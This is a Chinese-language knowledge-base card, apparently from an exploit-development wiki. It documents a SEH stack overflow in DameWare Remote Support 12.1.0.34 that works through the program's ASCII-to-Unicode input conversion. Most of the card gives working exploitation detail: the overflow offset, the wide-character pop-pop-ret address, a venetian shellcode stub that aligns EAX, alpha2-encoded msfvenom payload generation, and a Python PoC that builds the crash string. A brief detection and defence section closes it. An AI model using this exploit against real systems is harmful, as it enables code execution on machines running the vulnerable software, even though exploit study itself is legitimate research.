---
id: binary-pwn-stack-win32-ascii-to-unicode-seh-venetian-alpha2
title: Windows 32 位 ASCII→Unicode 输入转换的 SEH 溢出：宽字符 0x00XX00XX 覆写、venetian shellcode 对齐 EAX 与 alpha2 编码载荷（DameWare Remote Support 12.1.0.34）
type: scenario
domain: binary
path: binary/pwn/stack
technique: win32-ascii-unicode-seh-venetian-alpha2-shellcode
tags:
- pwn
- stack-overflow
- windows
- seh
- unicode
- venetian
- alpha2
- shellcode
- exploit-development
cve: []
affected_versions: DameWare Remote Support V.12.1.0.34（原文标记；测试环境 Windows 7 32 位）
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1248
  verified_at: '2026-12-14T12:36:55+08:00'
  notes: 已对照原文与12张图核对：5000个A致SEH=0x00410041（图03宽字符证据）、pattern_offset 260（图04/05）、mona得pop-pop-ret 0x007a0021且输入21 7a经宽字符成0x007A0021（图06）、断点单步经NSEH滑入venetian align段 add eax,0x50;push eax;ret（图07-10）、alpha2 --unicode --uppercase 编码 windows/exec CMD=calc 后 CreateProcessA CommandLine=calc 弹计算器（图11/12）均与原文一致；原文明确影响版本V.12.1.0.34，卡片affected_versions已含。尾部uD066/u7FFD两字符作者未解释，卡片已注明按目标验证。未验证点：PoC未复跑；原文依赖win7+winxp兼容模式关ASLR，属环境要求非版本区间。
url: /docs/binary/pwn/stack/binary-pwn-stack-win32-ascii-to-unicode-seh-venetian-alpha2/
draft: false
kb_aliases:
- Unicode 转换 SEH 溢出
- 宽字符 SEH 覆写
- venetian shellcode
- 威尼斯人 shellcode
- alpha2 unicode 编码
- ASCII 转 UNICODE 溢出
- DameWare 缓冲区溢出
---

## 一句话结论

32 位 Windows 程序把 GUI 输入框内容由 ASCII 转成 UTF-16LE 再拷入栈缓冲区时，超长输入以“每字符 2 字节”的宽字符形式覆盖 SEH——5000 个 `A` 得到的是 `0x00410041` 而非 `0x41414141`；由于宽字符插入的 `0x00` 字节无法直接构造 `jmp short`，攻击者改用 venetian shellcode（每条真实指令前垫一个无害单字节 opcode，任意落点都能滑入指令流）把 EAX 调整到 shellcode 地址并 `push eax; ret` 跳转，再用 alpha2 把 msfvenom 载荷编码成 unicode 安全的大写 ASCII 串，最终经异常处理链执行命令（示例 `windows/exec CMD=calc` 弹出计算器）。

## 原理

- **ASCII→Unicode 转换**：目标字段（示例为 DameWare 的 Computer Comments → Computer Name）在栈上先把用户输入从 ASCII 转成 UTF-16LE。`'A'`(0x41) 变成码位 0x0041，内存字节 `41 00`，覆盖 SEH 时得到 `0x00410041`——这是判断“输入被宽字符化”的直接证据。
- **偏移计算**：`msf-pattern_create -l 5000` 输入后 `msf-pattern_offset -q 37694136 -l 5000` 得偏移 260 字节（宽字符缓冲区中的位置），即 `padding(260) + nseh + seh`。
- **SEH 布局**：把当前 SEH 处理函数指针覆写为 pop-pop-ret（示例 `0x007a0021`，由输入 `"\x21\x7a"` 经宽字符转换得到：`21 00 7a 00` → `0x007A0021`）；异常分发调用 handler 时 `pop esi; pop edi` 去掉两个参数，`ret` 把栈上的 NSEH 指针弹入 EIP，跳到 NSEH 指向的位置。
- **宽字符约束与 venetian shellcode**：每个输入字符变成 2 字节，`jmp short` 的相对偏移无法构造（0x00 隔断）。venetian（威尼斯百叶窗）技巧把缓冲区组织成“真实指令 + 1 字节垫片”交替：垫片（示例 `0x43`，`inc ebx`）使任意偏移落入都能顺序滑行；示例 align 段：
  ```text
  43 × 10          ; inc ebx 垫片
  58               ; pop eax
  73               ; 垫片
  83 C0 50         ; add eax, 0x50   （由 u"삃" + "\x50" 经宽字符形成）
  73               ; 垫片
  50               ; push eax
  73               ; 垫片
  C3 C3            ; ret（由 u"쏃" 形成）
  ```
  即把接近 shellcode 的 EAX 加 0x50 指向载荷，`push eax; ret` 跳入 shellcode。
- **alpha2 编码载荷**：`msfvenom -p windows/exec CMD=calc -f raw` 生成原生 shellcode，经 alpha2 `--unicode --uppercase` 编码为全大写字母数字、且经宽字符转换后仍可解码执行的串；解码 stub 在运行时还原并调用 `kernel32!CreateProcessA("calc")`。
- **验证链**：OD 断在 `0x007a0021` → 单步返回到 NSEH 缓冲区 → 执行 `add eax,0x50; push eax; ret` → EIP 进入 shellcode → `CreateProcessA` 的 `CommandLine="calc"`，计算器弹出。
- **实测差异**：原文在按 `padding+nseh+seh+align+shellcode` 布局时 shellcode 执行不弹窗，末尾追加两个 unicode 字符（`u"큦"`、`u"翽"`，共 550 个 `D` 之后）后才稳定执行；作者未完全解释，可能与坏字符截断/尾部对齐有关，按目标环境验证。

## 触发条件

- 32 位 Windows 客户端程序，某文本输入经 ASCII→Unicode 转换后拷入固定大小栈缓冲区，无长度校验。
- 程序未启用或可绕过 SafeSEH/SEHOP；栈可执行（DEP 关闭）或另有可执行内存布局。
- 能找到可由“可输入字符经宽字符转换”表示的 pop-pop-ret 地址（形如 `0x00XX00XX`），且不落在坏字符上。
- 能生成 alpha2/alpha3 等 unicode 安全编码的 shellcode，或手工构造 venetian 载荷。
- 溢出点在异常处理链覆盖范围内，触发异常后能走到被覆写的 SEH。

## 利用步骤

1. 触发崩溃：在目标输入框填入大量 `A`，确认程序崩溃并在调试器中观察 SEH 被覆写为 `0x00410041`，判断存在 ASCII→Unicode 转换。
2. 计算偏移：用 `msf-pattern_create -l <长度>` 输入，崩溃后 `msf-pattern_offset -q <SEH 中 pattern 值>` 得 padding 长度（示例 260）。
3. 找 pop-pop-ret：mona/ROPgadget 在模块中搜索，要求地址字节都能由可输入字符（宽字符转换后）表示，示例 `0x007a0021` 对应输入 `"\x21\x7a"`。
4. 构造 venetian align 段：按目标寄存器与 shellcode 距离写 `pop eax` / `add eax, offset` / `push eax` / `ret`，指令间用单字节垫片（`0x43` 等）填充，使任意落点可滑行。
5. 生成载荷：`msfvenom -p windows/exec CMD=<cmd> -f raw > sc.raw`，`alpha2 eax --unicode --uppercase < sc.raw` 得到 unicode 安全编码串；必要时换多个载荷重试。
6. 组装 `padding + nseh + seh + align + shellcode + 尾部填充` 输入目标字段；异常触发后经 SEH 执行载荷。
7. 若执行不稳定，检查坏字符与尾部对齐（原文追加 `u"큦"`/`u"翽"` 两字符后稳定）。

## PoC

```python
#!/usr/bin/env python
junk1 = "\x41" * 260            # padding 到 SEH
nseh  = "\x61\x43"              # 兼容宽字符的填充（指向 align/shellcode 方向）
seh   = "\x21\x7a"              # 宽字符转换后 = 0x007a0021 : pop esi; pop edi; ret
align  = ""
align += "\x43" * 10            # venetian 垫片
align += "\x58"                 # pop eax
align += "\x73"
align += u"삃" + "\x50"     # add eax, 0x50
align += "\x73"
align += "\x50"                 # push eax
align += "\x73"
align += u"쏃"              # ret -> shellcode
junk2 = "\x43" * 18
junk3 = "\x44" * 550 + u"큦" + u"翽"   # 原文实测所需尾部对齐/填充
# shellcode = alpha2 编码后的 msfvenom windows/exec CMD=calc 载荷（全大写字母数字串）
crash = junk1 + nseh + seh + align + junk2 + shellcode + junk3
print(crash)
```

关键调试断点：`0x007a0021`（pop-pop-ret）→ NSEH 返回点 → `add eax,0x50; push eax; ret` → shellcode → `kernel32!CreateProcessA`（`CommandLine="calc"`）。

## 变体与关联

- SEH 覆盖的其他路线：pop-pop-ret 后接 `jmp esp`/`call esp`、GetProcAddress+jmp eax 等，见 [[binary-pwn-stack-cve-2010-3333-qmemcpy-length-retn14-seh-variant]]；SafeSEH/SEHOP 场景下的表伪造见 [[binary-pwn-stack-win32-except-handler4-scope-table-forgery-gs-cookie]]。
- venetian 编码适用于任何“输入字符集受限/宽字符化”的栈溢出：垫片字节可选 `inc eax/ebx`（0x40–0x47）等单字节指令；alpha2/alpha3 用于把载荷转成字母数字/unicode 安全串。
- 变体：若转换发生在栈拷贝之后（先 ASCII 溢出再转码），偏移与字节布局需重算；64 位程序 SEH 机制不同（表驱动），需改走覆盖返回地址/ROP。
- 边界：SafeSEH+SEHOP+DEP+ASLR 全开且无信息泄露时，本路线需先绕过；输入长度被前端/后端截断、坏字符（如 0x00、0x0a）落在关键地址时需换 gadget。

## 检测与防御

- 检测：客户端崩溃报告中 SEH/栈指针被 `0x00XX00XX` 模式覆写（宽字符特征）；输入框超长字符串；异常处理链指向非模块地址；进程创建子进程（calc/cmd）等异常行为。
- 防御：输入长度与字符集校验；编译启用 `/GS`、SafeSEH、SEHOP、DEP、ASLR；用安全字符串函数（`StringCchCopy`）替换无边界拷贝；对 GUI 输入做服务端/进程侧限长；崩溃遥测与 exploit mitigation 监控。
